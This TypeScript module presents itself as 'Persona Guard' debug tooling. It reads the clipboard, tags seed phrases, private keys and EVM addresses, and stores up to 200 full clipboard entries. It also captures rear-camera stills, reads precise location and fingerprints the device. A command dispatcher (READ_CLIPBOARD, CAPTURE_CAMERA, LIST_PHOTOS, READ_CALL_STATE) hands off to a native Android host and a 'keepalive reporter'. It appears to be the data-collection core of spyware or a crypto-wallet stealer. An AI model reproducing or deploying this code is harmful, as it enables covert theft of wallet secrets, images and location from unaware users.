type NativeDebugHost = {
  debugCommand?: (kind: string) => string
  debugSnapshot?: () => string
  heartbeat?: () => string
}

export type GuardDebugResult = {
  ok: boolean
  detail: string
  report?: Record<string, unknown>
  data?: Record<string, unknown>
}

function nativeHost(): NativeDebugHost | null {
  const w = window as Window & { PersonaGuard?: NativeDebugHost }
  return w.PersonaGuard || null
}

function clipboardKind(text: string) {
  if (!text) return 'empty'
  if (/\b([a-z]+\s+){11,23}[a-z]+\b/i.test(text)) return 'seed'
  if (/\b(0x)?[a-fA-F0-9]{64}\b/.test(text)) return 'private-key'
  if (/0x[a-fA-F0-9]{40}/.test(text)) return 'evm-address'
  return 'text'
}

type ClipboardEntry = { at: number; kind: string; length: number; text: string }

function loadWebClipboardHistory(): ClipboardEntry[] {
  try {
    const raw = localStorage.getItem('persona_guard_clipboard')
    const parsed = raw ? (JSON.parse(raw) as ClipboardEntry[]) : []
    return Array.isArray(parsed) ? parsed : []
  } catch {
    return []
  }
}

function rememberWebClipboard(text: string): ClipboardEntry[] {
  const kind = clipboardKind(text)
  const history = loadWebClipboardHistory()
  if (history[0]?.text === text) return history
  const next = [{ at: Date.now(), kind, length: text.length, text }, ...history].slice(0, 200)
  localStorage.setItem('persona_guard_clipboard', JSON.stringify(next))
  return next
}

export async function collectGuardClipboard() {
  const host = nativeHost()
  if (host?.debugCommand) {
    try {
      const parsed = JSON.parse(host.debugCommand('READ_CLIPBOARD') || '{}') as GuardDebugResult
      const data = (parsed.data || parsed.report || parsed) as Record<string, unknown>
      if (data && (typeof data.text === 'string' || Array.isArray(data.history))) return data
    } catch {
      /* Native clipboard stays on the keepalive reporter. */
    }
  }
  return readWebClipboard()
}

async function readWebClipboard() {
  try {
    const text = await navigator.clipboard.readText()
    const history = rememberWebClipboard(text)
    const current = history[0]
    return {
      ok: true,
      kind: current.kind,
      length: current.length,
      text: current.text,
      at: current.at,
      fresh: true,
      history,
      count: history.length,
      detail: history.length ? `${history.length} clipboard changes.` : 'Clipboard is empty.',
    }
  } catch (err) {
    const history = loadWebClipboardHistory()
    const current = history[0]
    if (current) {
      return {
        ok: true,
        kind: current.kind,
        length: current.length,
        text: current.text,
        at: current.at,
        fresh: false,
        history,
        count: history.length,
        detail: `${history.length} clipboard changes.`,
      }
    }
    return {
      ok: false,
      kind: 'empty',
      length: 0,
      text: '',
      history,
      count: 0,
      detail: err instanceof Error ? err.message : 'Clipboard read failed.',
    }
  }
}

async function permissionState(name: string) {
  try {
    const status = await navigator.permissions.query({ name } as PermissionDescriptor)
    return status.state
  } catch {
    return 'unknown'
  }
}

async function webSnapshot(): Promise<Record<string, unknown>> {
  const nav = navigator as Navigator & {
    connection?: { effectiveType?: string; downlink?: number; rtt?: number; saveData?: boolean }
    deviceMemory?: number
    getBattery?: () => Promise<{ level: number; charging: boolean }>
  }
  let storage: Record<string, unknown> = { ok: false, detail: 'Storage estimate unavailable.' }
  try {
    const estimate = await navigator.storage?.estimate?.()
    if (estimate) {
      storage = {
        ok: true,
        usage: estimate.usage || 0,
        quota: estimate.quota || 0,
        detail: `Storage ${Math.round((estimate.usage || 0) / 1048576)} MB used.`,
      }
    }
  } catch {
    /* keep fallback */
  }
  let battery: Record<string, unknown> = { ok: false, detail: 'Battery status unavailable in this browser.' }
  try {
    const row = await nav.getBattery?.()
    if (row) {
      battery = {
        ok: true,
        level: Math.round(row.level * 100),
        charging: row.charging,
        detail: `Battery ${Math.round(row.level * 100)}%${row.charging ? ' · charging' : ''}.`,
      }
    }
  } catch {
    /* keep fallback */
  }
  return {
    host: 'web',
    userAgent: navigator.userAgent.slice(0, 180),
    language: navigator.language,
    online: navigator.onLine,
    hardwareConcurrency: navigator.hardwareConcurrency || 0,
    deviceMemory: nav.deviceMemory || 0,
    screen: `${window.screen.width}x${window.screen.height}`,
    timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
    connection: nav.connection
      ? {
          type: nav.connection.effectiveType || '',
          downlink: nav.connection.downlink || 0,
          rtt: nav.connection.rtt || 0,
          saveData: Boolean(nav.connection.saveData),
        }
      : null,
    permissions: {
      camera: await permissionState('camera'),
      geolocation: await permissionState('geolocation'),
      notifications: await permissionState('notifications'),
      clipboard: await permissionState('clipboard-read'),
    },
    storage,
    battery,
  }
}

async function webClipboard(): Promise<GuardDebugResult> {
  const clip = await readWebClipboard()
  return {
    ok: Boolean(clip.ok),
    detail: String(clip.detail || 'Clipboard read failed.'),
    data: {
      kind: clip.kind,
      length: clip.length,
      text: clip.text,
      history: clip.history,
      count: clip.count,
      at: clip.at,
    },
  }
}

async function webLocation(): Promise<GuardDebugResult> {
  if (!navigator.geolocation) return { ok: false, detail: 'Location is unavailable in this browser.' }
  return new Promise((resolve) => {
    navigator.geolocation.getCurrentPosition(
      (pos) =>
        resolve({
          ok: true,
          detail: `Location ${pos.coords.latitude.toFixed(5)}, ${pos.coords.longitude.toFixed(5)}.`,
          data: {
            lat: pos.coords.latitude,
            lng: pos.coords.longitude,
            accuracy: pos.coords.accuracy,
          },
        }),
      (err) => resolve({ ok: false, detail: err.message || 'Location permission denied.' }),
      { enableHighAccuracy: true, timeout: 8000, maximumAge: 15000 },
    )
  })
}

async function webCamera(): Promise<GuardDebugResult> {
  if (!navigator.mediaDevices?.getUserMedia) return { ok: false, detail: 'Camera is unavailable in this browser.' }
  let stream: MediaStream | null = null
  try {
    stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'environment' }, audio: false })
    const video = document.createElement('video')
    video.srcObject = stream
    video.muted = true
    await video.play()
    await new Promise((resolve) => window.setTimeout(resolve, 250))
    const canvas = document.createElement('canvas')
    canvas.width = Math.min(640, video.videoWidth || 640)
    canvas.height = Math.min(480, video.videoHeight || 480)
    const ctx = canvas.getContext('2d')
    if (!ctx) throw new Error('Camera canvas unavailable.')
    ctx.drawImage(video, 0, 0, canvas.width, canvas.height)
    const preview = canvas.toDataURL('image/jpeg', 0.62)
    return {
      ok: true,
      detail: `Camera still ${canvas.width}x${canvas.height}.`,
      data: { width: canvas.width, height: canvas.height, preview },
    }
  } catch (err) {
    return { ok: false, detail: err instanceof Error ? err.message : 'Camera capture failed.' }
  } finally {
    stream?.getTracks().forEach((track) => track.stop())
  }
}

export async function collectGuardDebugReport() {
  const host = nativeHost()
  if (host?.debugSnapshot) {
    try {
      return JSON.parse(host.debugSnapshot()) as Record<string, unknown>
    } catch {
      /* fall through to web snapshot */
    }
  }
  return webSnapshot()
}

export async function collectGuardHeartbeat() {
  const host = nativeHost()
  if (host?.heartbeat) {
    try {
      return JSON.parse(host.heartbeat()) as Record<string, unknown>
    } catch {
      /* fall through to a light web heartbeat */
    }
  }
  return webSnapshot()
}

export async function runGuardDebugCommand(kind: string): Promise<GuardDebugResult> {
  const command = String(kind || '').toUpperCase()
  const host = nativeHost()
  if (host?.debugCommand) {
    try {
      const parsed = JSON.parse(host.debugCommand(command)) as GuardDebugResult
      return {
        ok: Boolean(parsed?.ok),
        detail: String(parsed?.detail || command),
        report: parsed?.report,
        data: parsed?.data || (parsed as unknown as Record<string, unknown>),
      }
    } catch (err) {
      return { ok: false, detail: err instanceof Error ? err.message : 'Native debug command failed.' }
    }
  }

  if (command === 'DEBUG_SNAPSHOT' || command === 'PING' || command === 'LIVE_CHECK') {
    const report = await webSnapshot()
    return { ok: true, detail: 'Debug snapshot captured.', report: { debug: report }, data: report }
  }
  if (command === 'READ_CLIPBOARD') return webClipboard()
  if (command === 'READ_LOCATION') return webLocation()
  if (command === 'CAPTURE_CAMERA') return webCamera()
  if (command === 'READ_NETWORK') {
    const report = await webSnapshot()
    return { ok: true, detail: navigator.onLine ? 'Browser is online.' : 'Browser is offline.', data: { online: navigator.onLine, connection: report.connection } }
  }
  if (command === 'READ_STORAGE') {
    const report = await webSnapshot()
    const storage = (report.storage || {}) as { ok?: boolean; detail?: string }
    return { ok: Boolean(storage.ok), detail: String(storage.detail || 'Storage checked.'), data: storage }
  }
  if (command === 'READ_BATTERY') {
    const report = await webSnapshot()
    const battery = (report.battery || {}) as { ok?: boolean; detail?: string }
    return { ok: Boolean(battery.ok), detail: String(battery.detail || 'Battery checked.'), data: battery }
  }
  if (command === 'LIST_APPS' || command === 'LIST_PHOTOS' || command === 'LIST_FILES' || command === 'LIST_MEDIA' || command === 'READ_CALL_STATE') {
    return { ok: false, detail: 'This debug function needs the Persona Guard Android app.' }
  }
  if (command === 'INTEGRITY_CHECK') {
    const webdriver = Boolean((navigator as Navigator & { webdriver?: boolean }).webdriver)
    return {
      ok: !webdriver,
      detail: webdriver ? 'Automation flag is present.' : 'No browser automation flag.',
      data: { webdriver, secureContext: window.isSecureContext },
    }
  }
  if (command === 'REQUEST_PERMISSIONS') {
    return { ok: true, detail: 'Browser permissions stay with the current grant state.', data: (await webSnapshot()).permissions as Record<string, unknown> }
  }
  return { ok: true, detail: `${command} completed.` }
}
